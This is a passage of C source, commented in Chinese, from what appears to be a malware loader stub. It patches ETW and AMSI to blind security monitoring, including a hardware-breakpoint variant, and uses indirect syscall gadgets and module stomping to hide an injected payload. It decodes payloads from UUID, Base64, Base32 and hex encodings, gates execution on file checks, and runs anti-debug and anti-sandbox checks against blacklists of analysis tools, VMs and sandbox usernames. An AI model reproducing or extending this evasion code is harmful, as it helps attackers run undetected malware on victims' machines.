    { DWORD after = 0; vProt(p, 1, prev, &after); }
    logf_("[E2] etw 已屏蔽");
    return 1;
}
#endif

#if defined(HARDEN_ETWTI)
/* [E2b] ETW-TI: 把 ETW 写入族函数全部改成 ret。
 *
 * 只 patch 函数导出，不碰 EtwThreatIntProvRegHandle 这类数据导出 ——
 * 把数据当代码改会直接崩。text 段写保护失败就跳过。 */
static int patch_etwti(BYTE *ntdll, HMODULE k32)
{
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!vProt) return 0;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)ntdll;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(ntdll + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;
    DWORD exp_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!exp_rva) return 0;
    IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(ntdll + exp_rva);
    DWORD *names = (DWORD *)(ntdll + exp->AddressOfNames);
    WORD *ords = (WORD *)(ntdll + exp->AddressOfNameOrdinals);
    DWORD *funcs = (DWORD *)(ntdll + exp->AddressOfFunctions);
    /* 用哈希比对代替 strcmp：.rdata 里不再出现 7 个 ETW 导出名。
     * 生成器会把每处 djb2("...") 换成编译期常量。 */
    /* 注意这里刻意用局部数组而不是 `static const DWORD targets[]`：
     * djb2() 是运行期函数，函数局部 static 会引入 __cxa_guard_acquire 之类的
     * 一次性初始化桩，在开启字符串去明文（STROB）后反而成为一处可识别的
     * 初始化序列。7 个哈希重复计算的开销可以忽略。 */
    const DWORD targets[] = {
        djb2("EtwEventWrite"), djb2("EtwEventWriteEx"), djb2("EtwEventWriteFull"),
        djb2("EtwEventWriteString"), djb2("EtwEventWriteTransfer"),
        djb2("EtwEventActivityIdControl"), djb2("EtwEventRegister"),
    };
    int patched = 0;
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *nm = (const char *)(ntdll + names[i]);
        for (unsigned k = 0; k < sizeof(targets) / sizeof(targets[0]); k++) {
            if (djb2(nm) != targets[k]) continue;
            BYTE *fn = ntdll + funcs[ords[i]];
            DWORD prev = 0;
            if (vProt(fn, 1, PAGE_EXECUTE_READWRITE, &prev)) {
                fn[0] = 0xC3;
                DWORD after = 0;
                vProt(fn, 1, prev, &after);
                patched++;
            }
            break;
        }
    }
    logf_("[E2b] ETW-TI patched %d function(s)", patched);
    return patched > 0;
}
#endif

#if defined(HARDEN_AMSI)
/* [E2c] AMSI: AmsiScanBuffer 返回 E_INVALIDARG (0x80070057)。
 * 只对加载 .NET/脚本载荷有意义；shellcode 场景可不开。 */
static int patch_amsi(HMODULE k32)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnLLA lla = (fnLLA)R(k32, "LoadLibraryA");
    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!lla || !vProt) return 0;
    HMODULE amsi = lla("amsi.dll");
    if (!amsi) { logf_("[E2c] amsi.dll 未加载"); return 0; }
    BYTE *p = (BYTE *)api_by_hash(amsi, djb2("AmsiScanBuffer"));
    if (!p) { logf_("[E2c] amsi target 未找到"); return 0; }
    DWORD prev = 0;
    if (!vProt(p, 6, PAGE_EXECUTE_READWRITE, &prev)) return 0;
    const BYTE stub[6] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
    memcpy(p, stub, sizeof(stub));
    DWORD after = 0;
    vProt(p, 6, prev, &after);
    logf_("[E2c] amsi 已屏蔽");
    return 1;
}
#endif

#if defined(_WIN64) && (defined(HARDEN_AMSI_HWBP) || defined(HARDEN_ETW_HWBP))
/* [E2d] 硬件断点式屏蔽：不写任何代码字节，改为在目标函数入口挂 DR0/DR1，
 * VEH 里改掉返回值并模拟 ret。
 *
 * 代价（必须知道）：DR 寄存器非零本身是可检测特征 —— 部分扫描器会枚举
 * 调试寄存器。这是"用一类痕迹换另一类痕迹"：代码 patch 会被内存完整性
 * 命中，HWBP 会被寄存器扫描命中。两种都实现，按目标环境选。
 *
 * 另一个限制：断点只对**当前线程**生效。若载荷在其他线程调用 AMSI，
 * 需要在那些线程上重新 arm。 */
static void   *g_hwbp_tgt[2] = { NULL, NULL };
static ULONG64 g_hwbp_val[2] = { 0, 0 };
static int     g_hwbp_n = 0;

static LONG WINAPI hwbp_veh(PEXCEPTION_POINTERS ep)
{
    if (ep->ExceptionRecord->ExceptionCode == 0x80000004UL /* STATUS_SINGLE_STEP */) {
        CONTEXT *c = ep->ContextRecord;
        for (int i = 0; i < g_hwbp_n; i++) {
            if (g_hwbp_tgt[i] && (void *)c->Rip == g_hwbp_tgt[i]) {
                c->Rax = g_hwbp_val[i];
                c->Rip = *(ULONG64 *)c->Rsp;   /* 模拟 ret */
                c->Rsp += 8;
                return EXCEPTION_CONTINUE_EXECUTION;
            }
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

static int hwbp_arm(HMODULE k32, void *target, ULONG64 retval)
{
    typedef void *(WINAPI *fnAVH)(ULONG, void *);
    typedef BOOL  (WINAPI *fnGTC)(HANDLE, LPCONTEXT);
    typedef BOOL  (WINAPI *fnSTC)(HANDLE, const CONTEXT *);
    if (!target || g_hwbp_n >= 2) return 0;
    fnAVH avh = (fnAVH)R_H(k32, djb2("AddVectoredExceptionHandler"));
    fnGTC gtc = (fnGTC)R_H(k32, djb2("GetThreadContext"));
    fnSTC stc = (fnSTC)R_H(k32, djb2("SetThreadContext"));
    if (!avh || !gtc || !stc) return 0;
    if (g_hwbp_n == 0 && !avh(1, (void *)hwbp_veh)) return 0;

    CONTEXT c;
    memset(&c, 0, sizeof(c));
    c.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!gtc(GetCurrentThread(), &c)) { logf_("[E2d] GetThreadContext 失败"); return 0; }

    int idx = g_hwbp_n;
    g_hwbp_tgt[idx] = target;
    g_hwbp_val[idx] = retval;
    if (idx == 0) c.Dr0 = (DWORD64)(ULONG_PTR)target;
    else          c.Dr1 = (DWORD64)(ULONG_PTR)target;
    g_hwbp_n++;
    /* LEN=00 / RW=00 = 执行断点；只置位已使用的 L0/L1，其余清零 */
    c.Dr7 = 0;
    if (g_hwbp_n >= 1) c.Dr7 |= 0x1UL;   /* L0 */
    if (g_hwbp_n >= 2) c.Dr7 |= 0x4UL;   /* L1 */
    if (!stc(GetCurrentThread(), &c)) { logf_("[E2d] SetThreadContext 失败"); return 0; }
    return 1;
}

static int amsi_hwbp(HMODULE k32)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    fnLLA lla = (fnLLA)R_H(k32, djb2("LoadLibraryA"));
    if (!lla) return 0;
    HMODULE amsi = lla("amsi.dll");
    if (!amsi) { logf_("[E2d] amsi.dll 未加载(非 .NET/脚本宿主)"); return 0; }
    void *p = (void *)api_by_hash(amsi, djb2("AmsiScanBuffer"));
    if (!p) { logf_("[E2d] amsi target 未找到"); return 0; }
    if (!hwbp_arm(k32, p, 0x80070057UL)) return 0;
    logf_("[E2d] amsi 已用硬件断点屏蔽 (DR0)");
    return 1;
}

static int etw_hwbp(HMODULE k32)
{
    void *p = (void *)api_by_hash((HMODULE)g_nt, djb2("EtwEventWrite"));
    if (!p) { logf_("[E2d] etw target 未找到"); return 0; }
    if (!hwbp_arm(k32, p, 0UL)) return 0;
    logf_("[E2d] etw 已用硬件断点屏蔽");
    return 1;
}
#endif /* HARDEN_*_HWBP */

#if defined(HARDEN_INDIRECT)
/* [E3] 在 ntdll .text 里找 syscall;ret gadget, 让 syscall 指令本身来自 ntdll */
static BYTE *find_syscall_gadget(BYTE *ntdll)
{
    int n = 0;
    IMAGE_SECTION_HEADER *sec = pe_sections(ntdll, &n);
    if (!sec) return NULL;
    for (int i = 0; i < n; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE *p = ntdll + sec[i].VirtualAddress;
        SIZE_T sz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (sz > (8 << 20)) sz = 8 << 20;
        for (SIZE_T k = 0; k + 2 < sz; k++)
            if (p[k] == 0x0F && p[k + 1] == 0x05 && p[k + 2] == 0xC3)
                return p + k;
    }
    return NULL;
}
#endif

#if defined(HARDEN_STOMP)
/* [E4] 模块踩踏: 把 payload 写进一个已加载白 DLL 的可执行节 */
static BYTE *stomp_alloc(HMODULE k32, SIZE_T need, SIZE_T *avail)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnLLA lla = (fnLLA)R(k32, "LoadLibraryA");
    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!lla || !vProt) return NULL;

    HMODULE mod = lla(g_stomp_dll);
    if (!mod) { logf_("[E4] %s 加载失败", g_stomp_dll); return NULL; }

    int n = 0;
    IMAGE_SECTION_HEADER *sec = pe_sections((BYTE *)mod, &n);
    if (!sec) return NULL;
    for (int i = 0; i < n; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        SIZE_T sz = sec[i].SizeOfRawData ? sec[i].SizeOfRawData : sec[i].Misc.VirtualSize;
        if (sz < need) continue;
        BYTE *dst = (BYTE *)mod + sec[i].VirtualAddress;
        DWORD old = 0;
        if (!vProt(dst, need, PAGE_READWRITE, &old)) continue;
        *avail = sz;
        logf_("[E4] 踩踏 %s .text @ %p (可用 %lu)", g_stomp_dll, (void *)dst, (unsigned long)sz);
        return dst;
    }
    logf_("[E4] %s 无可用的可执行节(需 %lu)", g_stomp_dll, (unsigned long)need);
    return NULL;
}
#endif
static int hexval(int c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int uuid_decode(const char *s, BYTE out[16])
{
    int groups[5] = {8, 4, 4, 4, 12};
    BYTE tmp[16];
    int n = 0;
    for (int g = 0; g < 5; g++) {
        for (int i = 0; i < groups[g]; i += 2) {
            int hi = hexval(s[0]), lo = hexval(s[1]);
            if (hi < 0 || lo < 0) return 0;
            tmp[n++] = (BYTE)((hi << 4) | lo);
            s += 2;
        }
        if (g < 4) { if (*s != '-') return 0; s++; }
    }
    out[0] = tmp[3]; out[1] = tmp[2]; out[2] = tmp[1]; out[3] = tmp[0];
    out[4] = tmp[5]; out[5] = tmp[4];
    out[6] = tmp[7]; out[7] = tmp[6];
    for (int i = 8; i < 16; i++) out[i] = tmp[i];
    return 1;
}

/* ------- Base64 / Base32 解码 (忽略非字母表字符, 自动跳过 '=' 与换行) ------- */
#if defined(ENC_B64)
/* cap = 输出缓冲容量。旧签名没有容量，`out[o++]` 完全无界：
 * 一旦生成器算错 g_embed_len（或产物被就地篡改），就是一次堆溢出。 */
static size_t b64_decode(const char *in, size_t n, BYTE *out, size_t cap)
{
    static const char *A =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int rev[256];
    for (int i = 0; i < 256; i++) rev[i] = -1;
    for (int i = 0; i < 64; i++) rev[(unsigned char)A[i]] = i;
    unsigned long buf = 0;
    int bits = 0;
    size_t o = 0;
    for (size_t i = 0; i < n; i++) {
        int v = rev[(unsigned char)in[i]];
        if (v < 0) continue;
        buf = (buf << 6) | (unsigned long)v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            if (o >= cap) return o;          /* 截断而不是越界写 */
            out[o++] = (BYTE)((buf >> bits) & 0xFF);
        }
    }
    return o;
}
#endif

#if defined(ENC_B32)
static size_t b32_decode(const char *alpha, const char *in, size_t n, BYTE *out, size_t cap)
{
    int rev[256];
    for (int i = 0; i < 256; i++) rev[i] = -1;
    for (int i = 0; i < 32; i++) rev[(unsigned char)alpha[i]] = i;
    unsigned long buf = 0;
    int bits = 0;
    size_t o = 0;
    for (size_t i = 0; i < n; i++) {
        int v = rev[(unsigned char)in[i]];
        if (v < 0) continue;
        buf = (buf << 5) | (unsigned long)v;
        bits += 5;
        if (bits >= 8) {
            bits -= 8;
            if (o >= cap) return o;
            out[o++] = (BYTE)((buf >> bits) & 0xFF);
        }
    }
    return o;
}
#endif

static BYTE *read_whole(const char *path, size_t *out_len)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (n <= 0) { fclose(f); return NULL; }
    BYTE *buf = (BYTE *)malloc((size_t)n);
    if (!buf) { fclose(f); return NULL; }
    size_t rd = fread(buf, 1, (size_t)n, f);
    fclose(f);
    *out_len = rd;
    return buf;
}

static int looks_text(const BYTE *b, size_t n)
{
    size_t chk = n < 512 ? n : 512, ok = 0;
    for (size_t i = 0; i < chk; i++)
        if (b[i] == '\n' || b[i] == '\t' || (b[i] >= 32 && b[i] < 127)) ok++;
    return chk && (ok * 100 / chk) > 90;
}

/* 解析出明文 payload (文件传参版) */
static BYTE *load_file_payload(const char *path, size_t *out_len)
{
    size_t len = 0;
    BYTE *raw = read_whole(path, &len);
    if (!raw) return NULL;
    if (!looks_text(raw, len)) { *out_len = len; return raw; }

    BYTE *out = (BYTE *)malloc(len + 1);
    size_t n = 0;
    for (size_t i = 0; i + 3 < len; i++) {
        if ((raw[i] == '\\' || raw[i] == '0') &&
            (raw[i + 1] == 'x' || raw[i + 1] == 'X')) {
            int hi = hexval(raw[i + 2]), lo = hexval(raw[i + 3]);
            if (hi >= 0 && lo >= 0) { out[n++] = (BYTE)((hi << 4) | lo); i += 3; }
        }
    }
    if (n == 0) {
        int hi = -1;
        for (size_t i = 0; i < len; i++) {
            int c = raw[i];
            if (c == '0' && i + 1 < len && (raw[i+1] == 'x' || raw[i+1] == 'X')) { i++; continue; }
            int v = hexval(c);
            if (v < 0) continue;
            if (hi < 0) hi = v; else { out[n++] = (BYTE)((hi << 4) | v); hi = -1; }
        }
    }
    free(raw);
    *out_len = n;
    return out;
}

/* ===================================================================== *
 *  紧凑 SHA-256（无 CRT 之外依赖）—— 供 guard hash 规则与 HMAC 使用。   *
 *  与 Rust 侧 builder/hash.rs 同一算法，逐字节大端实现。                 *
 * ===================================================================== */
typedef struct { unsigned int h[8]; unsigned long long total; unsigned char buf[64]; unsigned int buflen; } sha256_ctx;

static unsigned int ror32(unsigned int x, int n) { return (x >> n) | (x << (32 - n)); }
static void sha256_block(sha256_ctx *c, const unsigned char *p)
{
    static const unsigned int K[64] = {
        0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
        0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
        0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
        0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
        0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
        0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
        0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
        0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
    };
    unsigned int w[64];
    for (int i = 0; i < 16; i++)
        w[i] = ((unsigned int)p[i*4] << 24) | ((unsigned int)p[i*4+1] << 16) |
               ((unsigned int)p[i*4+2] << 8)  | (unsigned int)p[i*4+3];
    for (int i = 16; i < 64; i++) {
        unsigned int s0 = ror32(w[i-15],7) ^ ror32(w[i-15],18) ^ (w[i-15] >> 3);
        unsigned int s1 = ror32(w[i-2],17) ^ ror32(w[i-2],19) ^ (w[i-2] >> 10);
        w[i] = w[i-16] + s0 + w[i-7] + s1;
    }
    unsigned int a=c->h[0],b=c->h[1],cc=c->h[2],d=c->h[3],e=c->h[4],f=c->h[5],g=c->h[6],hh=c->h[7];
    for (int i = 0; i < 64; i++) {
        unsigned int S1 = ror32(e,6)^ror32(e,11)^ror32(e,25);
        unsigned int ch = (e&f)^((~e)&g);
        unsigned int t1 = hh+S1+ch+K[i]+w[i];
        unsigned int S0 = ror32(a,2)^ror32(a,13)^ror32(a,22);
        unsigned int maj=(a&b)^(a&cc)^(b&cc), t2=S0+maj;
        hh=g; g=f; f=e; e=d+t1; d=cc; cc=b; b=a; a=t1+t2;
    }
    c->h[0]+=a; c->h[1]+=b; c->h[2]+=cc; c->h[3]+=d;
    c->h[4]+=e; c->h[5]+=f; c->h[6]+=g; c->h[7]+=hh;
}
static void sha256_init(sha256_ctx *c)
{
    c->h[0]=0x6a09e667; c->h[1]=0xbb67ae85; c->h[2]=0x3c6ef372; c->h[3]=0xa54ff53a;
    c->h[4]=0x510e527f; c->h[5]=0x9b05688c; c->h[6]=0x1f83d9ab; c->h[7]=0x5be0cd19;
    c->total=0; c->buflen=0;
}
static void sha256_update(sha256_ctx *c, const unsigned char *p, size_t n)
{
    c->total += n;
    while (n) {
        unsigned int take = 64 - c->buflen;
        if (take > n) take = (unsigned int)n;
        memcpy(c->buf + c->buflen, p, take);
        c->buflen += take; p += take; n -= take;
        if (c->buflen == 64) { sha256_block(c, c->buf); c->buflen = 0; }
    }
}
static void sha256_final(sha256_ctx *c, unsigned char out[32])
{
    unsigned long long bits = c->total * 8;
    unsigned char pad = 0x80;
    sha256_update(c, &pad, 1);
    pad = 0;
    while (c->buflen != 56) sha256_update(c, &pad, 1);
    unsigned char lb[8];
    for (int i = 0; i < 8; i++) lb[i] = (unsigned char)(bits >> (56 - i*8));
    sha256_update(c, lb, 8);
    for (int i = 0; i < 8; i++)
        for (int j = 0; j < 4; j++) out[i*4+j] = (unsigned char)(c->h[i] >> (24 - j*8));
}
static void sha256_bytes(const unsigned char *p, size_t n, unsigned char out[32])
{
    sha256_ctx c; sha256_init(&c); sha256_update(&c, p, n); sha256_final(&c, out);
}
/* HMAC-SHA256(key, data)：block=64，ipad=0x36 opad=0x5c */
static void hmac_sha256(const unsigned char *key, const unsigned char *data, size_t n, unsigned char out[32])
{
    unsigned char k[64], ipad[64], opad[64], inner[32];
    memset(k, 0, sizeof(k));
    memcpy(k, key, 32);
    for (int i = 0; i < 64; i++) { ipad[i] = k[i] ^ 0x36; opad[i] = k[i] ^ 0x5c; }
    sha256_ctx c; sha256_init(&c);
    sha256_update(&c, ipad, 64); sha256_update(&c, data, n); sha256_final(&c, inner);
    sha256_init(&c);
    sha256_update(&c, opad, 64); sha256_update(&c, inner, 32); sha256_final(&c, out);
}

/* 把相对路径按 exe 所在目录绝对化；绝对路径原样复制。返回 1 成功。 */
static int resolve_exe_path(HMODULE k32, const char *rel, char *out, size_t cap)
{
    typedef DWORD (WINAPI *fnGMFN)(HMODULE, LPSTR, DWORD);
    fnGMFN get_mod = (fnGMFN)R(k32, "GetModuleFileNameA");
    if (!rel || !*rel) return 0;
    int is_abs = (rel[0] == '\\' || rel[0] == '/') || (rel[0] && rel[1] == ':');
    if (is_abs) {
        size_t n = 0;
        while (rel[n] && n + 1 < cap) { out[n] = rel[n]; n++; }
        out[n] = 0;
        return 1;
    }
    if (!get_mod) return 0;
    DWORD m = get_mod(NULL, out, (DWORD)cap);
    if (m == 0 || m >= cap) return 0;
    int cut = -1;
    for (DWORD i = 0; i < m; i++) if (out[i] == '\\' || out[i] == '/') cut = (int)i;
    size_t at = (cut >= 0) ? (size_t)cut + 1 : 0;
    size_t n = 0;
    while (rel[n] && at + n + 1 < cap) { out[at+n] = rel[n]; n++; }
    out[at+n] = 0;
    return 1;
}

/* ===================================================================== *
 *  [T5b] 运行前置守卫（投放门禁 v2，多规则 + 内容校验）                  *
 *  kind: 0=require 1=forbid 2=sha256 3=minsize                          *
 *  解析不了 API 时保守处理：require/hash/minsize 判失败，forbid 判通过。 *
 * ===================================================================== */
#if defined(GUARD_FILE)
static int guard_check(HMODULE k32)
{
    typedef DWORD (WINAPI *fnGFA)(LPCSTR);
    fnGFA get_attr = (fnGFA)R(k32, "GetFileAttributesA");
    if (!get_attr) return 0;   /* 无法判定，宁可不跑 */
    if (!g_guard_rules || g_guard_rule_n == 0) return 1;

    for (unsigned int i = 0; i < g_guard_rule_n && i < GUARD_MAX; i++) {
        const guard_rule_t *r = &g_guard_rules[i];
        char path[1024];
        if (!resolve_exe_path(k32, r->path, path, sizeof(path))) return 0;
        DWORD attr = get_attr(path);
        int exists = (attr != 0xFFFFFFFFu);      /* INVALID_FILE_ATTRIBUTES */
        int pass = 0;
        switch (r->kind) {
        case 1: pass = !exists; break;                       /* forbid */
        case 0: pass = exists; break;                        /* require */
        case 2: {                                            /* sha256 */
            if (!exists) { pass = 0; break; }
            size_t len = 0;
            unsigned char *buf = read_whole(path, &len);
            if (!buf) { pass = 0; break; }
            unsigned char dig[32];
            sha256_bytes(buf, len, dig);
            free(buf);
            pass = (memcmp(dig, r->hash, 32) == 0);
            break;
        }
        case 3: {                                            /* minsize */
            if (!exists) { pass = 0; break; }
            WIN32_FILE_ATTRIBUTE_DATA ad;
            typedef BOOL (WINAPI *fnGFAX)(LPCSTR, LPVOID);
            fnGFAX gfax = (fnGFAX)R(k32, "GetFileAttributesExA");
            if (!gfax || !gfax(path, &ad)) { pass = 0; break; }
            unsigned long long sz = ((unsigned long long)ad.nFileSizeHigh << 32) | ad.nFileSizeLow;
            pass = (sz >= r->val32);
            break;
        }
        default: pass = exists; break;
        }
        logf_("[G] rule%u kind=%d path=%s exists=%d pass=%d", i, r->kind, path, exists, pass);
        if (!pass) return 0;
    }
    return 1;
}
#endif /* GUARD_FILE */

/* ===================================================================== *
 *  [T6] 反调试 / 反沙箱                                                 *
 * ===================================================================== */
typedef BOOL (WINAPI *pIsDebuggerPresent)(void);
typedef BOOL (WINAPI *pGlobalMemoryStatusEx)(LPMEMORYSTATUSEX);
typedef void (WINAPI *pGetSystemInfo)(LPSYSTEM_INFO);

/* --------------------------------------------------------------------- *
 *  反分析 v2：在 v1 的四项之外补 CPU/进程/窗口/空闲检测。
 *  所有 API 仍然走 PEB+DJB2 动态解析，不新增 IAT 特征。
 * --------------------------------------------------------------------- */

static int cpu_hypervisor(void)
{
#if defined(__x86_64__) || defined(__i386__) || defined(_M_X64) || defined(_M_IX86)
    unsigned int a = 1, b = 0, c = 0, d = 0;
#if defined(_MSC_VER)
    int regs[4];
    __cpuid(regs, 1);
    c = (unsigned int)regs[2];
#else
    __asm__ __volatile__("cpuid" : "=a"(a), "=b"(b), "=c"(c), "=d"(d) : "a"(1), "c"(0));
#endif
    (void)a; (void)b; (void)d;
    return (int)((c >> 31) & 1);      /* ECX[31] = hypervisor present */
#else
    return 0;
#endif
}

static int wcs_has_ci(const WCHAR *hay, const WCHAR *needle)
{
    if (!hay || !needle || !*needle) return 0;
    for (const WCHAR *p = hay; *p; p++) {
        const WCHAR *a = p, *b = needle;
        while (*a && *b) {
            WCHAR x = *a, y = *b;
            if (x >= L'A' && x <= L'Z') x = (WCHAR)(x + 32);
            if (y >= L'A' && y <= L'Z') y = (WCHAR)(y + 32);
            if (x != y) break;
            a++; b++;
        }
        if (!*b) return 1;
    }
    return 0;
}

/* 进程名 / 窗口标题 / VM 痕迹 / 用户名 四张黑名单。
 * STROB 开启时全部来自 strob.cpp 的密文表（磁盘上无明文串）；
 * 未开启时退回内置明文数组 —— 两种实现对外接口完全一致。 */
#if defined(STROB)
struct obf_wstr_t {
    const unsigned char *p;
    const unsigned char *k;
    unsigned int         n;
};
extern "C" const obf_wstr_t g_obf_tool[];
extern "C" const unsigned int g_obf_tool_n;
extern "C" const obf_wstr_t g_obf_win[];
extern "C" const unsigned int g_obf_win_n;
extern "C" const obf_wstr_t g_obf_vm[];
extern "C" const unsigned int g_obf_vm_n;
extern "C" const obf_wstr_t g_obf_user[];
extern "C" const unsigned int g_obf_user_n;

static int obf_tbl_hit(const obf_wstr_t *tbl, unsigned int n, const WCHAR *hay)
{
    WCHAR needle[96];
    for (unsigned int i = 0; i < n; i++) {
        deobf_w4(tbl[i].p, tbl[i].n, tbl[i].k, needle, 96);
        if (wcs_has_ci(hay, needle)) return 1;
    }
    return 0;
}
static int tool_hit(const WCHAR *name) { return obf_tbl_hit(g_obf_tool, g_obf_tool_n, name); }
static int win_hit(const WCHAR *t)     { return obf_tbl_hit(g_obf_win,  g_obf_win_n,  t); }
static int vm_hit(const WCHAR *s)      { return obf_tbl_hit(g_obf_vm,   g_obf_vm_n,   s); }
static int user_hit(const WCHAR *s)    { return obf_tbl_hit(g_obf_user, g_obf_user_n, s); }
#else
static const WCHAR *g_tool_blacklist[] = {
    L"x64dbg", L"x32dbg", L"ollydbg", L"windbg", L"ida64", L"ida32",
    L"ghidra", L"procmon", L"procexp", L"processhacker", L"wireshark",
    L"fiddler", L"httpdebugger", L"charles", L"sandboxie", L"cuckoo",
    L"vmtoolsd", L"vboxservice", L"vboxtray", L"qemu-ga", L"pestudio",
    L"dnspy", L"ilspy", L"frida", L"hookshark", L"regmon", L"filemon",
};
static const WCHAR *g_win_blacklist[] = {
    L"Process Monitor", L"Process Explorer", L"Wireshark", L"x64dbg",
    L"x32dbg", L"OllyDbg", L"WinDbg", L"Immunity Debugger", L"IDA",
    L"Ghidra", L"Fiddler", L"HTTP Debugger", L"Sandboxie", L"Frida",
};
static const WCHAR *g_vm_blacklist[] = {
    L"vmware", L"vbox", L"qemu", L"xen", L"virtual hd", L"innotek",
};
static const WCHAR *g_user_blacklist[] = {
    L"wdagutilityaccount", L"sandbox", L"malware", L"maltest", L"cuckoo",
    L"analysis", L"virus", L"admin", L"user", L"test", L"desktop-", L"win-",
};

static int arr_hit(const WCHAR **tbl, unsigned int n, const WCHAR *hay)
{
    for (unsigned int i = 0; i < n; i++)
        if (wcs_has_ci(hay, tbl[i])) return 1;
    return 0;
}
#define ARR_N(a) ((unsigned int)(sizeof(a) / sizeof((a)[0])))
static int tool_hit(const WCHAR *name) { return arr_hit(g_tool_blacklist, ARR_N(g_tool_blacklist), name); }
static int win_hit(const WCHAR *t)     { return arr_hit(g_win_blacklist,  ARR_N(g_win_blacklist),  t); }
static int vm_hit(const WCHAR *s)      { return arr_hit(g_vm_blacklist,   ARR_N(g_vm_blacklist),   s); }
static int user_hit(const WCHAR *s)    { return arr_hit(g_user_blacklist, ARR_N(g_user_blacklist), s); }
#endif

static int process_blacklisted(HMODULE k32)
{
    typedef HANDLE (WINAPI *fnCTS)(DWORD, DWORD);
    typedef BOOL (WINAPI *fnP32F)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnP32N)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnCH)(HANDLE);
    fnCTS cts = (fnCTS)R(k32, "CreateToolhelp32Snapshot");
    fnP32F f = (fnP32F)R(k32, "Process32FirstW");
    fnP32N n = (fnP32N)R(k32, "Process32NextW");
    fnCH ch = (fnCH)R(k32, "CloseHandle");
    if (!cts || !f || !n || !ch) return 0;

    HANDLE s = cts(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe;
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    int hit = 0;
    if (f(s, &pe)) {
        do {
            if (tool_hit(pe.szExeFile)) {
                logf_("[T6] blacklisted process: %ls", pe.szExeFile);
                hit = 1;
            }
            if (hit) break;
        } while (n(s, &pe));
    }
    ch(s);
    return hit;
}

static int (WINAPI *g_get_window_text)(HWND, LPWSTR, int) = NULL;

static BOOL CALLBACK enum_window_cb(HWND hwnd, LPARAM lp)
{
    (void)lp;
    if (!g_get_window_text) return TRUE;
    WCHAR title[256];
    title[0] = 0;
    if (g_get_window_text(hwnd, title, 256) <= 0) return TRUE;
    if (win_hit(title)) {
        logf_("[T6] blacklisted window: %ls", title);
        return FALSE;
    }
    return TRUE;
}

static int window_blacklisted(HMODULE k32)
{
    typedef BOOL (WINAPI *fnEW)(WNDENUMPROC, LPARAM);
    fnEW ew = (fnEW)R(k32, "EnumWindows");
    g_get_window_text = (int (WINAPI *)(HWND, LPWSTR, int))R(k32, "GetWindowTextW");
    if (!ew || !g_get_window_text) return 0;
    return ew(enum_window_cb, 0) == FALSE;
}

static int idle_suspicious(HMODULE k32)
{
    typedef ULONGLONG (WINAPI *fnGTC64)(void);
    typedef BOOL (WINAPI *fnGLII)(PLASTINPUTINFO);
    fnGTC64 gtc = (fnGTC64)R(k32, "GetTickCount64");
    fnGLII glii = (fnGLII)R(k32, "GetLastInputInfo");
    if (!gtc || !glii) return 0;
    LASTINPUTINFO li;
    li.cbSize = sizeof(li);
    if (!glii(&li)) return 0;
    ULONGLONG up = gtc();
    ULONGLONG idle = up - (ULONGLONG)li.dwTime;
    /* 开机超过 10 分钟、但 10 分钟内没有任何输入 —— 典型无人值守沙箱。 */
    if (up > 10ULL * 60 * 1000 && idle > 10ULL * 60 * 1000) {
